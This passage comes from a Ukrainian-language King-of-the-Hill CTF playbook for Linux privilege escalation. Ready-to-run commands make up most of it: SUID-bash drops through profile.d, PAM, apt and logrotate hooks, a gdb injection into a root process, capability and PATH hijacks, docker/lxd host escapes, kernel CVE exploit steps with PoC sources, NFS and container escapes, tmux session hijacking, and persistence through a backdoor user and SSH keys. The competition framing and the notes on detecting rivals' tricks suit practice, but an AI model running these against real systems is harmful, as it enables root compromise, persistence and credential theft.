> `⚠ бан:` не лишай у `/etc/ld.so.preload` бібліотеку, яка падає: sshd/systemd перестануть стартувати — це «знесений сервіс». Тримай `/tmp/busybox` (статичний) для відкату.

### 5.5 `/etc/profile.d/`, PAM, apt-hook

```bash
# [ЦІЛЬ] profile.d — спрацює, коли root відкриє login-shell (ssh/cron з bash -l)
printf 'cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb\n' > /etc/profile.d/zz-pwn.sh
# ціна: 0–30 хв (негайно лише якщо root логіниться)

# [ЦІЛЬ] PAM — виконати свій скрипт при автентифікації через su/sshd (від root)
U=root                                     # ← будь-який наявний користувач
printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod 4755 /tmp/rb\n' > /tmp/p.sh; chmod 755 /tmp/p.sh
printf 'auth optional pam_exec.so quiet /tmp/p.sh\n' >> /etc/pam.d/su
su - $U          # → /tmp/rb -p
```
> `⚠ бан:` синтаксична помилка в `/etc/pam.d/*` блокує вхід УСІМ, включно з тобою — «сервіс лежить». Спершу `cp /etc/pam.d/su /tmp/su.bak`, перевіряй одразу після правки.

```bash
# [ЦІЛЬ] apt-hook — root-команда на наступному "apt update" (умовно, 0–60 хв)
printf 'APT::Update::Pre-Invoke {"cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb";};\n' > /etc/apt/apt.conf.d/99pwn

# [ЦІЛЬ] logrotate (якщо /etc/logrotate.d writable) — payload + create-права
printf '/var/log/x.log {\n  daily\n  rotate 1\n  create 4755 root root\n  postrotate\n    cp /bin/bash /tmp/rb\n  endscript\n}\n' > /etc/logrotate.d/x
```

### 5.6 `/etc/ld.so.conf.d/` — чому це НЕ працює саме по собі

```bash
# [ЦІЛЬ] запис у конф не достатньо: ld.so читає /etc/ld.so.cache, який перегенеровує ldconfig (root)
echo /tmp/lib > /etc/ld.so.conf.d/00pwn.conf     # без ldconfig ефекту 0
```
Висновок: якщо вже маєш доступ до `/etc/ld.so.conf.d` — використовуй `/etc/ld.so.preload` (§5.4), це той самий рівень доступу й працює негайно.

---

## 6. Capabilities

```bash
# [ЦІЛЬ]
getcap -r / 2>/dev/null
cat /proc/self/status | grep -E 'CapEff|CapPrm'    # свої caps (hex)
capsh --print 2>/dev/null | head -20               # якщо є libcap2-bin
```

| Capability | Пряма дія | Команда |
|---|---|---|
| `cap_setuid` | стати root | `./python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'` |
| `cap_setuid` (perl) | те саме | `./perl -e 'use POSIX qw(setuid);setuid(0);exec "/bin/sh";'` |
| `cap_setgid` | gid 0 / група shadow, disk | `./python3 -c 'import os;os.setgid(0);os.system("/bin/sh")'` |
| `cap_dac_read_search` | читати БУДЬ-який файл | `./cat /root/.ssh/id_rsa` або `./tar -cf /tmp/s.tar /etc/shadow` → розпакувати |
| `cap_dac_override` | писати будь-куди | `./tee /etc/sudoers.d/99x <<< 'pwn ALL=(ALL) NOPASSWD: ALL'` |
| `cap_sys_ptrace` | ін'єкція в root-процес | gdb, див. нижче |
| `cap_sys_admin` | mount/namespaces (мультиплікатор, не самостійний root) | §6.2 |
| `cap_net_raw` | снифінг трафіку спільної машини | §6.3 |
| `cap_net_admin` | `⚠ бан:` зміна маршрутів/фаєрволу (3.3) — заборонено; легально: нічого, це не наш вектор | — |
| `cap_sys_module` | завантажити модуль ядра = root | `⚠ бан:` ризик покласти машину; легальна альтернатива — §5.4 LD_PRELOAD |

```bash
pgrep -a -u root | grep -vE 'systemd|sshd|init' | head     # 1) обери ОЧИМА безпечний root-процес
PID=169                                                     # 2) ← впиши його PID (cron/app-демон)
gdb -p "$PID" -batch -ex 'call (int)system("cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb")'
/tmp/rb -p
```
> `⚠ бан:` атака на PID 1 / sshd / systemd зависає сервіс = «машина без сервісів» (3.3). Вибирай безпечний root-процес (cron, app-демон).

### 6.2 cap_sys_admin — чесно про межі

Сам по собі не дає root: `mount`/`setns` без DAC-прав не читає чужі файли. Реальні зв'язки:
```bash
# [ЦІЛЬ] підмінити файл, який читає root-процес, через overlay поверх його теки
PID=169                                                     # ← PID безпечного root-процесу (див. pgrep вище)
mkdir -p /tmp/up /tmp/wk /tmp/mnt
mount -t overlay overlay -o lowerdir=/opt/app,upperdir=/tmp/up,workdir=/tmp/wk /tmp/mnt
printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod 4755 /tmp/rb\n' > /tmp/mnt/run.sh  # root-cron викличе НАШУ версію
nsenter -t $PID -m -u -i -n -p -- id
```

### 6.3 cap_net_raw — цінність саме на KotH

```bash
# [ЦІЛЬ] чужий трафік тієї ж машини: паролі до БД/SSH, чужі reverse shell
timeout 30 tcpdump -i any -A -s0 'tcp port 21 or tcp port 23 or tcp port 3306 or tcp port 5432' 2>/dev/null | grep -iE 'pass|user|login'
timeout 30 tcpdump -i any -A -s0 'tcp[tcpflags] & tcp-push != 0' 2>/dev/null | grep -aiE 'bestCTF\{|password|sudo'
```
> Це пасивне читання власної машини — легально. `⚠ бан:` активне втручання в чужий трафік (RST-ін'єкція, ARP-спуфінг) = DoS/перешкода (3.3, 3.9).

---

## 7. PATH і relative-path hijack

```bash
# [ЦІЛЬ] 1) чи є записувана тека в PATH або системі
echo "$PATH" | tr ':' '\n' | while read d; do [ -w "$d" ] && echo "WRITABLE PATH DIR: $d"; done
find / -writable -type d 2>/dev/null | grep -Ev '^/(proc|sys|run)' | head -30
# 2) чи є "." у PATH (тоді працює навіть без sudo)
echo "$PATH" | grep -qE '(^|:)\.(:|$)' && echo "'.' у PATH"

# 3) хто кличе команди без абсолютного шляху
grep -rhE '^\s*[a-z][a-z0-9_-]+ ' /etc/cron.d/ /etc/cron.daily/ /opt/*.sh /usr/local/bin/*.sh 2>/dev/null | head -20
```

Три різні контексти — різні PATH, не плутай:

| Контекст | PATH, який бачить процес | Хто керує |
|---|---|---|
| твій shell | `$PATH` (успадкований) | ти |
| cron | `/usr/bin:/bin` (з `PATH=` у `/etc/crontab` або дефолт) | треба писати в `/usr/bin` або `/bin` |
| systemd unit | `/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin` | треба писати в одну з цих |
| `sudo` з `secure_path` | фіксований з sudoers | не підміниш |
| SUID без `secure_path` | **твій** `$PATH` | підмінюй вільно (крім `LD_*`) |

```bash
# [ЦІЛЬ] робочий шаблон (SUID/скрипт кличе "service" без шляху)
printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod 4755 /tmp/rb\n' > /tmp/service
chmod 755 /tmp/service
PATH=/tmp:$PATH /opt/suid_or_script
/tmp/rb -p

# [ЦІЛЬ] якщо писати можна лише в /usr/local/bin (systemd-контекст)
MISSING=backup                                   # ← імʼя команди, яку скрипт кличе без шляху
printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod 4755 /tmp/rb\n' > "/usr/local/bin/$MISSING"
chmod 755 "/usr/local/bin/$MISSING"
```

Діагностика, яку саме команду шукає бінарник:

```bash
# [ЦІЛЬ]
strace -f -e trace=execve -s 200 /opt/bin 2>&1 | grep -E 'ENOENT|execve'
# ENOENT "tar" без слеша → PATH hijack; абсолютний шлях → шукай інше
```

---

## 8. Групи (`id`)

```bash
# [ЦІЛЬ]
id
for g in docker podman lxd disk adm shadow staff kvm input systemd-journal video; do
  id -nG | tr ' ' '\n' | grep -qx "$g" && echo ">>> ПРИВІЛЕЙОВАНА ГРУПА: $g"
done
```

| Група | Що дає | Команда |
|---|---|---|
| `docker` | root хоста (монтуємо `/`) | `docker images` → `docker run -v /:/mnt --rm -it <image> chroot /mnt sh` |
| `docker` без образів | треба свій rootfs | `docker import alpine-minirootfs.tar.gz a:1` → далі як вище |
| `lxd` | root хоста | `lxc image list` → §8.1 |
| `disk` | сирий диск → `/etc/shadow` | `debugfs -R 'cat /etc/shadow' /dev/sda1` |
| `adm` | читати логи | `grep -riE 'pass.{0,3}sudo' /var/log/ 2>/dev/null` |
| `shadow` | `/etc/shadow` | `cat /etc/shadow` → крек на Kali |
| `staff` | запис у `/usr/local` | §7 (PATH) |
| `systemd-journal` | журнал: чужі команди, інколи креди | `journalctl -q --no-pager -g 'sudo\|COMMAND'` |
| `kvm` | доступ до RAM гостьових VM | низька цінність на KotH — пропусти |
| `input` | `/dev/input/event*` | **низька цінність**: SSH-натискання НЕ проходять через `/dev/input`; працює лише для локальних TTY/консолі |

### 8.1 docker / lxd — повні рецепти

```bash
# [ЦІЛЬ] docker
docker ps 2>/dev/null; docker images 2>/dev/null
docker run -v /:/mnt --rm -it "$(docker images -q | head -1)" chroot /mnt sh
# усередині: /mnt — корінь ХОСТА
cat /mnt/etc/shadow | head -2
echo "TEAM" > /mnt/root/king.txt          # одразу, поки є root

# [ЦІЛЬ] lxd (потрібен будь-який локальний образ)
IMG=$(lxc image list -c f --format csv 2>/dev/null | head -1 | cut -d, -f1)
lxc init $IMG pwn -c security.privileged=true
lxc config device add pwn host disk source=/ path=/mnt/root recursive=true
lxc start pwn && lxc exec pwn -- /bin/sh
# усередині: /mnt/root — корінь хоста
```

> `⚠ бан:` не видаляй і не зупиняй чужі контейнери/образи — це «знесені сервіси» (3.3). Свої контейнери прибирай сам (`docker rm -f pwn`).

---

## 9. Ядро: таблиця рішень (остання черга — 10–30 хв + ризик)

```bash
# [ЦІЛЬ] вхідні дані
uname -r; cat /etc/os-release | grep -E '^(ID|VERSION_ID)='
sysctl kernel.unprivileged_userns_clone 2>/dev/null          # 1 → працюють userns-експлойти
grep -E 'CONFIG_USER_NS|CONFIG_NF_TABLES|CONFIG_INIT_ON_ALLOC_DEFAULT_ON' /boot/config-$(uname -r) 2>/dev/null
which gcc cc make python3 perl                              # чи взагалі є чим зібрати
```

| CVE | Діапазон | PoC | Надійність | Ризик для машини | Вердикт |
|---|---|---|---|---|---|
| **CVE-2021-4034** PwnKit | `polkit 0.105–0.120` (будь-який SUID `pkexec` до фіксу 01.2022; Ubuntu 20.04/22.04 старі, Debian 10/11) | `arthepsy/CVE-2021-4034` або `ly4k/PwnKit` | дуже висока | дуже низький | **перший серед CVE** |
| **CVE-2022-0847** DirtyPipe | `5.8–5.16.11 / 5.15.25 / 5.10.102` (`5.8 ≤ k < 5.16.11`, `5.8 ≤ k < 5.15.25`, `5.8 ≤ k < 5.10.102`) | `AlexisAhmed/CVE-2022-0847-*` (exploit-1) | висока | низький (exploit-1 пише `/etc/passwd` і відновлює) | **другий** |
| **CVE-2016-5195** DirtyCow | `2.6.22–4.8.3` (`2.6.22 ≤ k < 4.8.3 / 4.7.9 / 4.4.26`) | `dirtycow/dirtycow.c`, `firefart` | середня (гонка) | низький | третій, якщо старе ядро |
| **CVE-2023-2640 / CVE-2023-32629** GameOver(lay) | Ubuntu 22.04 LTS (ядра 5.19, 6.2 від Ubuntu; для CVE-2023-32629 також Ubuntu 20.04 ядро 5.4) | `Ubu22` PoC / `CVE-2023-2640` | висока | низький | Ubuntu → майже завжди варто пробувати |
| **CVE-2021-22555** netfilter | `2.6 – 5.11` | `google/security-research` (static 32-bit) | середня | середній | коли інші не підходять |
| **CVE-2023-32233** nftables | `≤ 6.3.1` | `Liuk3r/CVE-2023-32233` | середня | середній | потрібні `libmnl`, `libnftnl` |
| **CVE-2021-3156** Baron Samedit | sudo `1.8.2 – 1.9.5p1` | `blasty/CVE-2021-3156` | середня | низький (падає лише sudo) | спершу через §1.3 |
| **CVE-2024-1086** nf_tables | `5.14–6.6` (`5.14 ≤ k ≤ 6.6`; патчі: 6.6.14+, 6.1.75+, 5.15.148+, 5.10.209+) | `Notselwyn/CVE-2024-1086` | дуже висока (99.4%) | **високий** | див. попередження нижче |
| **CVE-2024-48990** needrestart | `needrestart < 3.8` (`0.8 ≤ needrestart < 3.8`; Ubuntu Server дефолт з 21.04) | власний PoC, 6 рядків | висока | низький | працює, коли root сам запускає needrestart (apt/`unattended-upgrades`) |

```bash
# [ЦІЛЬ] CVE-2021-4034 — polkit 0.105–0.120, найкращий вибір за замовчуванням
which pkexec                              # є → ймовірно вразливий (polkit < фіксу)
ls -la /usr/bin/pkexec                    # мусить бути SUID (-rwsr-xr-x)
dpkg -l policykit-1 2>/dev/null           # polkit 0.105–0.120
# [KALI] curl -fsSL https://raw.githubusercontent.com/ly4k/PwnKit/main/PwnKit -o ~/ctf/tools/PwnKit
#        (готовий self-contained бінарник, ПРАЦЮЄ без gcc і без мережі на цілі)
# [ЦІЛЬ] curl -s http://10.8.<G>.x/PwnKit -o /tmp/PwnKit && chmod +x /tmp/PwnKit
# [ЦІЛЬ] /tmp/PwnKit            # інтерактивний root shell
# [ЦІЛЬ] /tmp/PwnKit 'id'       # одна команда
# (варіант збірки з джерел: gcc -shared PwnKit.c -o PwnKit -Wl,-e,entry -fPIC)

# [ЦІЛЬ] DirtyPipe exploit-1 (ядра 5.8–5.16.11 / 5.15.25 / 5.10.102; пише /etc/passwd, відновлює після себе)
# [KALI] git clone https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits && cd $_
# [KALI] bash compile.sh                                       # exploit-1, exploit-2
# [ЦІЛЬ] ./exploit-1                                           # пароль root стає "piped" → su root

# [ЦІЛЬ] GameOver(lay) — Ubuntu 22.04 LTS (5.19/6.2; для 32629 також Ubuntu 20.04 ядро 5.4)
# 1) payload, який САМ викликає setuid(0) (bash цього не робить):
cat > /tmp/cap.c <<'EOF'
#include <unistd.h>
int main(void){ setgid(0); setuid(0); execl("/bin/sh","sh","-p",(char*)0); return 0; }
EOF
gcc -o /tmp/cap /tmp/cap.c
# 2) кладемо його в "lower", ставимо scoped-cap, змушуємо kernel скопіювати в "upper":
unshare -rm bash -c '
  rm -rf /tmp/ov && mkdir -p /tmp/ov/{lower,upper,work,m}
  cp /tmp/cap /tmp/ov/lower/cap
  setcap cap_setuid+ep /tmp/ov/lower/cap
  mount -t overlay overlay -o rw,lowerdir=/tmp/ov/lower,upperdir=/tmp/ov/upper,workdir=/tmp/ov/work /tmp/ov/m
  touch /tmp/ov/m/cap'
# 3) ПОЗА userns — ВИРІШАЛЬНИЙ тест: getcap показує cap_* в ОБОХ випадках,
#    різниця лише в прихованому rootid у security.capability (перевіряється ядром при запуску)
getcap /tmp/ov/upper/cap          # cap_setuid=ep — є що перевіряти
/tmp/ov/upper/cap                 # uid=0 → ВРАЗЛИВО; "Operation not permitted"/звичайний uid → пропатчено

# [ЦІЛЬ] CVE-2024-48990 needrestart (Ubuntu Server, needrestart < 3.8)
dpkg -l needrestart 2>/dev/null | tail -1        # 3.6 / 3.7 → вразливий
# 1) payload: Python сам імпортує sitecustomize при старті, якщо він є в PYTHONPATH
#    (чистий .py — gcc на цілі не потрібен)
mkdir -p ~/pylib
cat > ~/pylib/sitecustomize.py <<'EOF'
import os
if os.getuid() == 0:                      # спрацьовує лише коли інтерпретатор root
    os.system("cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb")
EOF
# 2) свій довгограючий python-процес із отруєним PYTHONPATH — needrestart читає його /proc/PID/environ
PYTHONPATH=$HOME/pylib python3 -c 'import time; time.sleep(99999)' &
# 3) чекати, поки root запустить needrestart (apt, unattended-upgrades, таймер)
timeout 600 bash -c 'while [ ! -u /tmp/rb ]; do sleep 5; done'; /tmp/rb -p    # 10 хв — стеля
```
> Той самий механізм закриває `CVE-2024-48992` (Ruby: `RUBYLIB` + `enc/encdb.so`) і `CVE-2024-10224` (Perl `ScanDeps`, файл з іменем `perl|`). Перевірка, чи взагалі є сенс: `systemctl list-timers | grep -i needrestart` або `grep -rl needrestart /etc/apt/apt.conf.d/`.

> `⚠ бан:` **CVE-2024-1086 у публічному PoC навмисно викликає kernel panic після відпрацювання** — це падіння машини/spontaneous reboot = «вимкнена ціль» (3.3). Використовуй лише якщо (а) інших шляхів немає, (б) ти вже не на горі, і (в) готовий, що етап для тебе закінчиться. Легальна альтернатива: PwnKit / DirtyPipe / sudo-CVE.

> `⚠ бан:` `exploit-2` у DirtyPipe модифікує реальний SUID-бінарник і вимагає ручного відкату. Не залишай систему з пошкодженим `sudo`/`passwd` — це «знесений сервіс». Відкат: мати `/tmp/sudo.bak` (або використовуй `exploit-1`, він відновлює сам).

Правило вибору: **CVE з низьким ризиком падіння + точний збіг версії**. Невідповідний target-ID у `sudo-hax-me-a-sandwich` = впаде лише sudo, не машина — це прийнятно.

---

## 10. NFS `no_root_squash` (з нашої Kali)

Довідник §11 дає базу. Тут — нюанси, які економлять 10 хвилин.

```bash
# [ЦІЛЬ] чи є взагалі NFS і які експорти
ss -tln | grep -E ':2049|:111'
cat /etc/exports 2>/dev/null; cat /proc/fs/nfs/exports 2>/dev/null
mount | grep -i nfs

# [KALI] перевірка ззовні (без монтування)
showmount -e 10.0.<G>0.10
```

```bash
# [KALI] експлуатація (тільки якщо в опціях є no_root_squash і rw)
sudo mkdir -p /mnt/nfs
sudo mount -t nfs -o vers=3,nolock 10.0.<G>0.10:/export /mnt/nfs
sudo cp /bin/bash /mnt/nfs/rb && sudo chmod 4755 /mnt/nfs/rb
# [ЦІЛЬ]
/export/rb -p                     # root

# швидший і «тихіший» варіант — не бінарник, а ключ:
# [KALI] sudo mkdir -p /mnt/nfs/rootkey && sudo cp ~/.ssh/id_ed25519.pub /mnt/nfs/rootkey/authorized_keys
#        і якщо експортується корінь (/) — писати просто в /root
```

Нюанси:

| Симптом | Причина | Що робити |
|---|---|---|
| `mount` висить | версія NFS / lockd | `-o vers=3,nolock,proto=tcp` |
| `rb` не має SUID на цілі | `nosuid` на клієнтському монтуванні | шукай інший експорт |
| файл створився як `nobody` | `root_squash` (дефолт) | вектор закритий, йди далі |
| експорт read-only | `ro` | можна лише читати (флаги, конфіги) |

> `⚠ бан:` не роби `exportfs -o ...` і не перезапускай `nfs-server` — це зміна сервісу (3.3). Тільки читання конфігурації й запис у дозволений експорт.

---

## 11. Ми в контейнері: перевірки й вихід

```bash
# [ЦІЛЬ] контейнер чи ні
ls -la /.dockerenv 2>/dev/null; cat /proc/1/cgroup | head -3
cat /proc/self/mountinfo | grep -E 'overlay|docker|kube' | head -3
cat /proc/1/status | grep -E 'CapEff|Seccomp'
ls -la /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
ls /var/run/secrets/kubernetes.io/serviceaccount/ 2>/dev/null
```

**Головне питання KotH:** чи видно ЗВІДСИ `/root/king.txt`? Якщо `/root` не змонтований — container-root балів не дає.

```bash
# [ЦІЛЬ]
ls -la /root/ 2>/dev/null; mount | grep -E ' /root| / '
```

| Знайшов | Вихід |
|---|---|
| `/var/run/docker.sock` доступний | `docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it <image> chroot /mnt sh` |
| privileged (`CapEff` ~ `000001ffffffffff`, `/dev/sda` видно) | `mkdir /mnt/h && mount /dev/sda1 /mnt/h && chroot /mnt/h sh` |
| hostPID (`ps aux` показує PID 1 хоста) | `nsenter -t 1 -m -u -i -n -p -- /bin/sh` |
| k8s SA-токен | `TOKEN=$(cat /var/run/secrets/.../token); curl -sk -H "Authorization: Bearer $TOKEN" https://kubernetes.default/api/v1/namespaces/kube-system/secrets/` |
| cgroup v1 writable (`/sys/fs/cgroup/*/release_agent`) | класичний `release_agent` escape |
| нічого з цього | вихід = вразливість сервісу/ядра на ХОСТІ, не контейнера |

> `⚠ бан:` не видаляй файли в змонтованому `/` хоста і не роби `mount -o remount` на системних теках — це модифікація системи (3.3).

---

## 11.5 Техніки з KotH-нотаток самурая, яких немає вище

Джерело: [way-of-cybersamurai/king-of-the-hill-koth](https://way-of-cybersamurai.gitbook.io/main/red-team-notes/king-of-the-hill-koth/notes).
Це те, що реально роблять суперники на THM/HTB KotH — отже, готуйся саме до цього.

### 11.5.1 Підміна `lsattr` (найковарніша) — і чому наш моніторинг її бачить

```bash
# [ЦІЛЬ] так робить суперник: прикидається, що прапорців немає
mv /usr/bin/lsattr /usr/bin/lsattr1
printf '#!/bin/sh\necho "no no no"\n' > /usr/bin/lsattr && chmod +x /usr/bin/lsattr
lsattr /root/king.txt          # ← брехня
chattr -i /root/king.txt       # ← а це вже працює, бо прапорців і не було
```
**Захист у нас:** `kothmon.sh` питає прапорці у **статичного** `kingd --status`
(`FS_IOC_GETFLAGS` сирими syscall'ами), а не в `lsattr`. Якщо `lsattr` відсутній
або зламаний — секція `king` показує `via lsattr` і попереджає.
```bash
# [ЦІЛЬ] перевірка, чи не підмінено базові утиліти
for b in lsattr chattr ps ls ss netstat who w kill; do
  p=$(command -v "$b") || { echo "MISSING $b"; continue; }
  [ -x "$p" ] && head -c2 "$p" | grep -q '#!' && echo "SCRIPT(!) $b -> $(head -1 "$p")"
done
```
`⚠ бан:` підміняти `ls`/`ps` **у себе на машині проти суперників** — це саботаж
спільного середовища (3.3/3.5); а от **виявити** підміну і повернути оригінал —
це патчинг, дозволено.

### 11.5.2 Прапорці через python, без `chattr`

```bash
# [ЦІЛЬ] те саме, що samurai's "Python chattr": 0x40086602 = FS_IOC_SETFLAGS
python3 -c "import fcntl,os,struct;fd=os.open('/root/king.txt',os.O_RDONLY);fcntl.ioctl(fd,0x40086602,struct.pack('i',0x00000020))"  # +append
python3 -c "import fcntl,os,struct;fd=os.open('/root/king.txt',os.O_RDONLY);fcntl.ioctl(fd,0x40086602,struct.pack('i',0x00000010))"  # +immutable
python3 -c "import fcntl,os,struct;fd=os.open('/root/king.txt',os.O_RDONLY);fcntl.ioctl(fd,0x40086602,struct.pack('i',0))"           # зняти
```
Навіщо: `chattr` може бути відсутнім, заміненим або заблокованим AppArmor'ом —
а python є майже завжди. Наш `kingd` робить рівно це саме, тільки сирими syscall'ами.

### 11.5.3 «Mount trick» — чужий king.txt поверх нашого

```bash
# [ЦІЛЬ] як робить суперник (kingkit-стиль)
dd if=/dev/zero of=/dev/shm/root_f bs=1M count=64
mkfs.ext3 /dev/shm/root_f -q
mkdir -p /dev/shm/sqashfs && mount -o loop /dev/shm/root_f /dev/shm/sqashfs
echo "ENEMY" > /dev/shm/sqashfs/king.txt
mount -o ro,remount /dev/shm/sqashfs
mount -o bind /dev/shm/sqashfs/king.txt /root/king.txt   # ← скоринг читає ENEMY
```
**Наш захист:** `kingd` на кожному проході парсить `/proc/self/mountinfo` і робить
`umount2(MNT_DETACH)` для всього, що змонтовано на `king.txt`, `/root` або `/`.
Перевірено тестом: bind-mount знімається, вміст повертається.

### 11.5.3b Перехоплення чужої tmux/screen-сесії (THM Lion — `TMUX=` трюк)

Найсильніша річ у райтапі Lion, і в нас її не було. Якщо root (або суперник під
root) тримає сесію в tmux/screen, ти **не** потребуєш ні пароля, ні експлойта —
достатньо вказати `TMUX` на чужий сокет:

```bash
# [ЦІЛЬ] знайти чужі мультиплексори
ls -la /tmp/tmux-* /tmp/.tmux* /var/run/screen 2>/dev/null
ps -eo user,pid,args | grep -E '[t]mux|[s]creen'
ls -la /proc/*/fd 2>/dev/null | grep -i 'tmux\|screen'

# [ЦІЛЬ] підключитись до чужого сокета (Lion: TMUX=/.dev/session,1234,0)
export TMUX=/tmp/tmux-0/default,<PID>,0     # формат: <socket>,<server_pid>,<session>
tmux                                          # ти вже в чужій сесії, з її правами
# аналог для screen:
screen -x <user>/<session>
```

Чому працює: `tmux` довіряє сокету в `/tmp` (або вказаному через `TMUX`), а не
перевіряє, чи ти той самий користувач — сокет створюється з правами **того**, хто
запустив сервер. У райтапі Lion це дало сесію без sudo взагалі.

**Захист (і це те, що варто зробити на своїй горі):**
```bash
# [ЦІЛЬ] не лишати root-мультиплексорів; усе робити в ssh-сесії
tmux kill-server 2>/dev/null; screen -wipe 2>/dev/null
# якщо tmux справді потрібен — тільки приватний сокет:
tmux -S /root/.tmux-private new -s work
chmod 700 /root/.tmux-private
```
Наш `kothmon.sh` показує чужі `tmux`/`screen` у секції `proc` (фільтр за
`tmux|screen`), тож підозрілу сесію видно на дашборді.

### 11.5.4 Стеження за чужою сесією (їхній `monitoring.md`)

```bash
# [ЦІЛЬ] читаємо, що суперник робить просто зараз (працює, поки він не root)
w; last -i > /tmp/origin.log; lastlog | head
tail -F /dev/pts/N &            # його ввід/вивід у реальному часі
watch -n2 'ss -tnp | grep ESTAB'
```
Це **легально** і дає найбільше інформації за етап: видно, який експлойт він
запускає, і можна встигнути закрити дірку або забрати його креденшели.
`⚠ бан:` `cat /dev/urandom > /dev/pts/N` і циклічні `pkill` — саме те, що
самурай називає «Kickout&Fun»; правила 3.3/3.5 це забороняють.

### 11.5.5 Збір прапорців (їхній `collecting.md`)

```bash
# [ЦІЛЬ] прапорці KotH лежать НЕ лише в /root
find / -name 'flag*.txt' -o -name 'flag' 2>/dev/null | grep -vE '^/(proc|sys)'
grep -ril 'bestctf{\|thm{\|HTB{' /home /var/www /opt /srv /tmp 2>/dev/null | head -20
ls -la /home/*/flag* /root/flag* 2>/dev/null
```
`⚠ бан:` **не видаляй і не змінюй** знайдені прапорці (правило 3.3) — здавай через
платформу. Це найдешевші бали після гори, і їх легко проґавити, женучись за root.

### 11.5.6 Виживання після ресету/вибивання (їхній `persistence.md`)

```bash
# [ЦІЛЬ] тихий канал, що не впадає у вічі в who/ss так, як інтерактивний ssh
ssh -T user@host 'bash -s' < /dev/null     # -T: без pty, без запису в utmp

# [ЦІЛЬ] власний root-акаунт, якщо /etc/passwd writable (легально: це наш хост)
useradd -m -s /bin/bash backupuser && echo 'backupuser:<pass>' | chpasswd

# [ЦІЛЬ] другий ключ у /root/.ssh — переживає зміну пароля й закриття діри
```
`⚠ бан:` `kernel.modules_disabled=1` (є в самурая як «disable rootkit») на спільній
машині — це вимкнення можливостей **усім**, включно зі скорингом і мережею; 3.3/3.5.
А `sudo chmod u-s` на **чужому** SUID — це патчинг (дозволено), на власному
`kingd` — не потрібно, він і так root-демон.

---

## 12. Руткіт конкурента: детект і «безкоштовний root»

Якщо суперник уже на горі, він майже завжди лишає `LD_PRELOAD`-руткіт (`/etc/ld.so.preload`) + приховані PID. **Твої динамічні інструменти в цей момент БРЕШУТЬ**: `ls`, `cat`, `ps`, `find` показують підроблене. Правило: ground truth — тільки статичні бінарники.

```bash
# [ЦІЛЬ] 0) статика ЗАЗДАЛЕГІДЬ. У нашому kit це вже є:
#     /root/.kc/kgremove  — читає/чистить ld.so.preload
#     /root/.kc/procscan  — PID-и повз захуканий ps (сирий getdents64)
#     /root/.kc/kingd     — утримувач гори
# немає kit'а — бери busybox:
/tmp/busybox ls -la /etc | grep -i preload
/tmp/busybox cat /etc/ld.so.preload
/tmp/busybox ps | head -30
/tmp/busybox find / -name '*.so' -newer /etc/hostname 2>/dev/null | head
```

```bash
# [ЦІЛЬ] 1) непрямі ознаки (працюють навіть коли файли фейкуються)
LD_DEBUG=libs /bin/true 2>&1 | grep -iE 'preload|/tmp|/dev/shm'   # ld.so сам розкаже, що вантажить
cat /proc/self/maps | grep -vE '/(lib|usr/lib)' | head            # свої підозрілі мапінги
stat /etc/ld.so.preload 2>/dev/null; /tmp/busybox stat /etc/ld.so.preload 2>/dev/null   # розбіжність = hook
lsattr /root/king.txt; /tmp/busybox lsattr /root/king.txt          # те саме
ss -tlnp 2>/dev/null | grep -vE 'sshd|:80|:22'; /tmp/busybox netstat -tln 2>/dev/null
```

**Чому статика обходить руткіт:** `/etc/ld.so.preload` читає динамічний лінкер (`ld.so`) при старті *динамічно злінкованого* процесу. Статичний бінарник лінкера не має взагалі → жоден `.so` не вантажиться → усі hook'и (`open`, `readdir`, `unlink`, `stat`) не діють. Так само не діє `LD_PRELOAD` на setuid-бінарниках (secure-exec).

```bash
# [ЦІЛЬ] 2) зняти чужий руткіт (статика, бо динамічний rm сам під hook'ом)
/root/.kc/kgremove --list          # спершу збережи рядок — це доказ для оргів
/root/.kc/kgremove                 # truncate ld.so.preload (безпечніше за rm)
/root/.kc/kgremove --purge         # + видалити сам .so, якщо треба назавжди
# без kit'а:
/tmp/busybox cat /etc/ld.so.preload && /tmp/busybox rm -f /etc/ld.so.preload
```

```bash
# [ЦІЛЬ] 3) «безкоштовний root»: артефакти, які суперник лишив відкритими
/root/.kc/procscan --compare                    # PID-и, яких не бачить ps
/root/.kc/procscan --hidden                     # усе з gid != 0
/tmp/busybox find /tmp /var/tmp /dev/shm -perm -4000 -type f 2>/dev/null
/tmp/busybox find / -perm -4000 -type f -newer /etc/hostname 2>/dev/null
ls -la /root/.ssh/authorized_keys 2>/dev/null       # нові ключі — часто поточного власника гори
grep -c '' /root/.ssh/authorized_keys 2>/dev/null
crontab -l -u root 2>/dev/null; cat /var/spool/cron/crontabs/root 2>/dev/null   # їхній beacon
```
Знайдений `/tmp/.b` з SUID-root — це вже готовий root: `/tmp/.b -p` → §«Після root», а руткіт знімай **після** того, як записав своє ім'я (щоб не втратити доступ).

> `⚠ бан:` прибирати чужі ключі/рядки — легально (захист своєї машини), але `rm -rf /tmp/*` або видалення чужих сервісних файлів = «знесені сервіси» (3.3). Видаляй рядок, не файл.

> **Наш власний захист гори** (статичний `kingd` + `kingguard.so`) — уже в `src/king/`; тут не дублюю. Головне для privesc: твій власний preload-руткіт має бути fail-safe (`geteuid()==0` + тригер-файл), інакше він ламає sshd і ти втрачаєш машину.

---

## Після root (≤5 команд)

```bash
# [ЦІЛЬ] 1 — захопити гору (immutable знімаємо ПЕРЕД записом, ставимо ПІСЛЯ)
chattr -i -a /root/king.txt 2>/dev/null; echo "TEAM" > /root/king.txt && chattr +i /root/king.txt 2>/dev/null; cat /root/king.txt
# надійніше — відразу kit, він і переписує, і ставить прапорці, і тримає:
#   cd /root/.kc && bash deploy.sh -t 'TEAM' 
# 2 — свій ключ, щоб не залежати від щойно використаної діри
[ -f /tmp/k.pub ] || ssh-keygen -t ed25519 -N '' -f /tmp/k -q    # ключ згенеровано на Kali й перенесено
